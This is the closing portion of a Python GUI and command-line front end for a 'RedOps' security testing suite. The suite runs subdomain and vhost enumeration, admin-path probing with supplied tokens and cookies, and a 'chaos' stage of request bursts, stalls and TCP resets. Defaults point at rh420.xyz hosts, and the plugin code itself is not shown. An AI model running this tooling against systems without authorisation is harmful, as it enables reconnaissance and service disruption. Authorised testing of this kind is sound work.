        self.ct_var = tk.BooleanVar(value=init.ct_discovery)
        ttk.Checkbutton(opts, text="CT Discovery", variable=self.ct_var).pack(side=tk.LEFT, padx=6)
        self.vhost_var = tk.BooleanVar(value=init.vhost_probe)
        ttk.Checkbutton(opts, text="VHost Probe", variable=self.vhost_var).pack(side=tk.LEFT, padx=6)

        ext = ttk.Frame(card, style="Card.TFrame")
        ext.grid(row=4, column=0, columnspan=6, sticky=tk.EW, pady=(2, 2))

        _lbl(ext, "Stall(s):").pack(side=tk.LEFT)
        self.stall_var = tk.StringVar(value=str(init.stall_sec))
        ttk.Entry(ext, textvariable=self.stall_var, width=5).pack(side=tk.LEFT, padx=(2, 6))

        _lbl(ext, "RST Count:").pack(side=tk.LEFT)
        self.rst_var = tk.StringVar(value=str(init.rst_count))
        ttk.Entry(ext, textvariable=self.rst_var, width=5).pack(side=tk.LEFT, padx=(2, 10))

        self.chaos_var = tk.BooleanVar(value=True)
        ttk.Checkbutton(ext, text="Run chaos suite", variable=self.chaos_var).pack(side=tk.LEFT, padx=6)

        _lbl(ext, "Baseline (drift diff):").pack(side=tk.LEFT)
        self.baseline_var = tk.StringVar(value=init.baseline)
        ttk.Entry(ext, textvariable=self.baseline_var, width=40).pack(side=tk.LEFT, padx=(2, 4), fill=tk.X, expand=True)
        ttk.Button(ext, text="Browse", command=self._pick_baseline).pack(side=tk.LEFT)

        stats_bar = ttk.Frame(outer, style="Card.TFrame", padding=8)
        stats_bar.pack(fill=tk.X, pady=(0, 8))
        self.stat_labels: Dict[str, ttk.Label] = {}
        for k in ("CRITICAL", "HIGH", "MEDIUM", "LOW", "PASS", "INFO"):
            lbl = ttk.Label(stats_bar, text=f"{k}: 0", style="Stat.TLabel")
            lbl.pack(side=tk.LEFT, padx=12)
            self.stat_labels[k] = lbl

        cmd_bar = ttk.Frame(outer, style="Bg.TFrame")
        cmd_bar.pack(fill=tk.X, pady=(0, 6))

        self.run_btn = ttk.Button(cmd_bar, text="RUN AIO FULL SUITE", style="Run.TButton", command=self._start_run)
        self.run_btn.pack(side=tk.LEFT, padx=(0, 8))

        ttk.Button(cmd_bar, text="Plugin Manager…", command=self._open_plugin_manager).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(cmd_bar, text="Export JSON", command=self._export_json).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(cmd_bar, text="Save Baseline", command=self._save_baseline).pack(side=tk.LEFT, padx=(0, 6))
        ttk.Button(cmd_bar, text="Clear", command=self._clear_all).pack(side=tk.LEFT, padx=(0, 12))

        ttk.Label(cmd_bar, text="Severity:", style="Text.TLabel").pack(side=tk.LEFT, padx=(0, 4))
        self.filter_var = tk.StringVar(value="ALL")
        cb = ttk.Combobox(cmd_bar, textvariable=self.filter_var,
                          values=["ALL", "CRITICAL", "HIGH", "MEDIUM", "LOW", "PASS", "INFO"],
                          width=10, state="readonly")
        cb.pack(side=tk.LEFT)
        cb.bind("<<ComboboxSelected>>", lambda _e: self._refresh_tree())

        self.status_lbl = ttk.Label(cmd_bar, text="READY", style="Text.TLabel")
        self.status_lbl.pack(side=tk.RIGHT)

        split = ttk.PanedWindow(outer, orient=tk.VERTICAL)
        split.pack(fill=tk.BOTH, expand=True)

        cols = ("severity", "module", "target", "ms", "title")
        self.tree = ttk.Treeview(split, columns=cols, show="headings", height=15)
        for col, heading, width, anchor in (
            ("severity", "SEVERITY", 100, tk.W),
            ("module", "MODULE", 145, tk.W),
            ("target", "TARGET", 260, tk.W),
            ("ms", "MS", 80, tk.E),
            ("title", "FINDING", 640, tk.W),
        ):
            self.tree.heading(col, text=heading)
            self.tree.column(col, width=width, anchor=anchor)
        self.tree.bind("<<TreeviewSelect>>", self._on_select)
        split.add(self.tree, weight=3)

        self.detail_box = scrolledtext.ScrolledText(split, bg="#090d12", fg="#e6edf3",
                                                    font=("Consolas", 10), height=9,
                                                    wrap=tk.WORD, state=tk.DISABLED)
        split.add(self.detail_box, weight=1)

    def _pick_files(self) -> None:
        chosen = filedialog.askopenfilenames(filetypes=[("Target lists", "*.txt *.json"), ("All files", "*.*")])
        if chosen:
            cur = self.files_var.get().strip()
            self.files_var.set(((cur + " ") if cur else "") + " ".join(chosen))

    def _pick_wordlist(self) -> None:
        chosen = filedialog.askopenfilename(filetypes=[("Wordlists", "*.txt *.lst"), ("All files", "*.*")])
        if chosen:
            self.wordlist_var.set(chosen)

    def _pick_baseline(self) -> None:
        chosen = filedialog.askopenfilename(filetypes=[("Baseline JSON", "*.json"), ("All files", "*.*")])
        if chosen:
            self.baseline_var.set(chosen)

    def _open_plugin_manager(self) -> None:
        dlg = PluginManagerDialog(self.root, PLUGIN_REGISTRY)
        self.root.wait_window(dlg.top)

    def _clear_all(self) -> None:
        self.findings.clear()
        self.latest_report = None
        self._refresh_tree()
        self._update_stats()
        self._set_detail("")

    def _set_detail(self, text: str) -> None:
        self.detail_box.config(state=tk.NORMAL)
        self.detail_box.delete("1.0", tk.END)
        if text:
            self.detail_box.insert(tk.END, text)
        self.detail_box.config(state=tk.DISABLED)

    def _on_select(self, _evt: Any) -> None:
        sel = self.tree.selection()
        if not sel:
            return
        try:
            idx = int(sel[0])
        except (TypeError, ValueError):
            return
        if 0 <= idx < len(self.findings):
            f = self.findings[idx]
            self._set_detail(
                f"Severity:    {f.severity}\n"
                f"Module:      {f.module}\n"
                f"Target:      {f.target}\n"
                f"Elapsed:     {f.elapsed_ms} ms\n"
                f"Finding:     {f.title}\n"
                f"Evidence:    {f.evidence or 'n/a'}\n"
                f"Remediation: {f.remediation or 'n/a'}\n"
            )

    def _sort_findings(self) -> None:
        rank = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "PASS": 4, "INFO": 5}
        self.findings.sort(key=lambda f: (rank.get(f.severity, 9), f.module, f.target))

    def _refresh_tree(self) -> None:
        for iid in self.tree.get_children():
            self.tree.delete(iid)
        flt = self.filter_var.get()
        for i, f in enumerate(self.findings):
            if flt != "ALL" and f.severity != flt:
                continue
            self.tree.insert("", tk.END, iid=str(i), values=(f.severity, f.module, f.target, f.elapsed_ms, f.title))

    def _update_stats(self) -> None:
        counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "PASS": 0, "INFO": 0}
        for f in self.findings:
            counts[f.severity] = counts.get(f.severity, 0) + 1
        for k, v in counts.items():
            self.stat_labels[k].config(text=f"{k}: {v}")

    def _start_run(self) -> None:
        if self.running:
            return
        try:
            cfg = {
                "domains": [x.strip() for x in re.split(r"[\s,]+", self.domains_var.get()) if x.strip()],
                "files": [x.strip() for x in self.files_var.get().split() if x.strip()],
                "wordlist": self.wordlist_var.get().strip(),
                "target_url": self.target_url_var.get().strip(),
                "probe_path": self.probe_var.get().strip() or "/health",
                "protected_path": self.prot_var.get().strip() or "/api/admin",
                "origin": self.origin_var.get().strip() or "https://rh420.xyz",
                "bearer_token": self.bearer_var.get().strip(),
                "xsrf_token": self.xsrf_var.get().strip(),
                "socket_id": self.socket_var.get().strip(),
                "cookie": self.cookie_var.get().strip(),
                "concurrency": max(1, int(self.conc_var.get() or "12")),
                "timeout": max(0.5, float(self.timeout_var.get() or "5.0")),
                "burst_count": max(0, int(self.burst_var.get() or "40")),
                "burst_concurrency": max(1, int(self.burst_conc_var.get() or "16")),
                "stall_sec": max(0.0, float(self.stall_var.get() or "2.0")),
                "rst_count": max(0, int(self.rst_var.get() or "25")),
                "samples": max(1, int(self.samples_var.get() or "4")),
                "ct_discovery": bool(self.ct_var.get()),
                "vhost_probe": bool(self.vhost_var.get()),
                "baseline": self.baseline_var.get().strip(),
                "run_chaos": bool(self.chaos_var.get()),
            }
        except ValueError as exc:
            messagebox.showerror("Invalid Configuration", str(exc))
            return

        state = load_plugin_state()
        enabled = {n for n in PLUGIN_REGISTRY.all_names() if state.get(n, PLUGIN_REGISTRY.plugins[n].default_enabled)}
        cfg["enabled_plugins"] = enabled

        self.running = True
        self.run_btn.config(state=tk.DISABLED)
        self.status_lbl.config(text=f"RUNNING ({len(enabled)} plugins)…")
        self.findings.clear()
        self._refresh_tree()
        self._update_stats()

        def _worker() -> None:
            try:
                _, rep = asyncio.run(execute_aio_pipeline(cfg, on_finding=lambda item: self.ui_queue.put(("finding", item))))
                self.ui_queue.put(("done", rep))
            except Exception as exc:
                self.ui_queue.put(("error", f"{type(exc).__name__}: {exc}"))

        threading.Thread(target=_worker, daemon=True).start()

    def _export_json(self) -> None:
        if not self.latest_report:
            messagebox.showinfo("No Report", "Run the AIO suite before exporting JSON.")
            return
        dest = filedialog.asksaveasfilename(defaultextension=".json", filetypes=[("JSON files", "*.json")])
        if dest:
            Path(dest).write_text(json.dumps(self.latest_report, indent=2), encoding="utf-8")
            self.status_lbl.config(text=f"EXPORTED -> {Path(dest).name}")

    def _save_baseline(self) -> None:
        if not self.latest_report:
            messagebox.showinfo("No Report", "Run the AIO suite before saving a baseline.")
            return
        dest = filedialog.asksaveasfilename(defaultextension=".json", initialfile="baseline.json",
                                            filetypes=[("JSON files", "*.json")])
        if dest:
            Path(dest).write_text(json.dumps(self.latest_report, indent=2), encoding="utf-8")
            self.status_lbl.config(text=f"BASELINE -> {Path(dest).name}")

    def _poll_queue(self) -> None:
        try:
            while True:
                try:
                    kind, payload = self.ui_queue.get_nowait()
                except queue.Empty:
                    break
                try:
                    if kind == "finding":
                        self.findings.append(payload)
                        self._refresh_tree()
                        self._update_stats()
                    elif kind == "done":
                        self.latest_report = payload or None
                        self.running = False
                        self.run_btn.config(state=tk.NORMAL)
                        self.status_lbl.config(text=f"DONE @ {utc_now()}")
                        self._sort_findings()
                        self._refresh_tree()
                    elif kind == "error":
                        self.running = False
                        self.run_btn.config(state=tk.NORMAL)
                        self.status_lbl.config(text="ERROR")
                        messagebox.showerror("Execution Error", str(payload))
                except Exception as exc:
                    print(f"[ui-poll] handler error: {type(exc).__name__}: {exc}", file=sys.stderr)
        finally:
            self.root.after(100, self._poll_queue)


# ============================================================================
# CLI
# ============================================================================

def parse_cli() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Turnkey AIO Tkinter GUI & AsyncIO Scoped RedOps Perspectives, Enumeration, Failover & Chaos Suite")
    p.add_argument("--headless", action="store_true", help="Run without GUI")
    p.add_argument("--domains", nargs="*", default=list(DEFAULT_SCOPED_DOMAINS))
    p.add_argument("--subdomains", nargs="*", default=[])
    p.add_argument("--wordlist", default="")
    p.add_argument("--files", nargs="*", default=[])
    p.add_argument("--primary-urls", nargs="*", default=[])
    p.add_argument("--fallback-urls", nargs="*", default=[])
    p.add_argument("--target-url", default="https://api.rh420.xyz")
    p.add_argument("--probe-path", default="/api/site-status")
    p.add_argument("--protected-path", default="/api/admin")
    p.add_argument("--origin", default="https://rh420.xyz")
    p.add_argument("--referer", default="https://rh420.xyz/")
    p.add_argument("--bearer-token", default="")
    p.add_argument("--xsrf-token", default="")
    p.add_argument("--socket-id", default="")
    p.add_argument("--cookie", default="")
    p.add_argument("--samples", type=int, default=4)
    p.add_argument("--concurrency", type=int, default=12)
    p.add_argument("--timeout", type=float, default=5.0)
    p.add_argument("--burst-count", type=int, default=40)
    p.add_argument("--burst-concurrency", type=int, default=16)
    p.add_argument("--stall-sec", type=float, default=2.0)
    p.add_argument("--rst-count", type=int, default=25)
    p.add_argument("--ct-discovery", action="store_true")
    p.add_argument("--vhost-probe", action="store_true")
    p.add_argument("--baseline", default="")
    p.add_argument("--save-baseline", default="")
    p.add_argument("--json-out", default="")
    p.add_argument("--plugins", nargs="*", default=None,
                   help="Explicit list of plugin names to enable (overrides state file)")
    p.add_argument("--no-chaos", action="store_true", help="Skip the chaos suite (framing/burst/RST)")
    p.add_argument("--list-plugins", action="store_true", help="Print plugin list and exit")
    p.add_argument("--plugin-dir", nargs="*", default=[], help="Extra plugin directories to scan")
    return p.parse_args()


def main() -> int:
    args = parse_cli()

    if args.plugin_dir:
        global PLUGIN_DIRS
        PLUGIN_DIRS = tuple(PLUGIN_DIRS) + tuple(Path(p) for p in args.plugin_dir)
    PLUGIN_REGISTRY.discover(PLUGIN_DIRS)

    if args.list_plugins:
        for name in PLUGIN_REGISTRY.all_names():
            p = PLUGIN_REGISTRY.plugins[name]
            print(f"{name:24s} [{p.category:8s}] {p.description}")
        return 0

    try:
        if args.headless:
            cfg = vars(args).copy()
            cfg["run_chaos"] = not args.no_chaos
            if args.plugins is not None:
                cfg["enabled_plugins"] = set(args.plugins)
            else:
                state = load_plugin_state()
                cfg["enabled_plugins"] = {
                    n for n in PLUGIN_REGISTRY.all_names()
                    if state.get(n, PLUGIN_REGISTRY.plugins[n].default_enabled)
                }
            code, report = asyncio.run(execute_aio_pipeline(cfg))
            if report:
                for f in report.get("findings", []):
                    print(f"[{f['severity']:<8}] [{f['module']:<16}] {f['target']} — {f['title']}")
            return code

        root = tk.Tk()
        RedOpsAIOConsole(root, args)
        root.mainloop()
        return 0
    except KeyboardInterrupt:
        print("\n[interrupted]", file=sys.stderr)
        return 130
    except Exception as exc:
        print(f"FATAL: {type(exc).__name__}: {exc}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
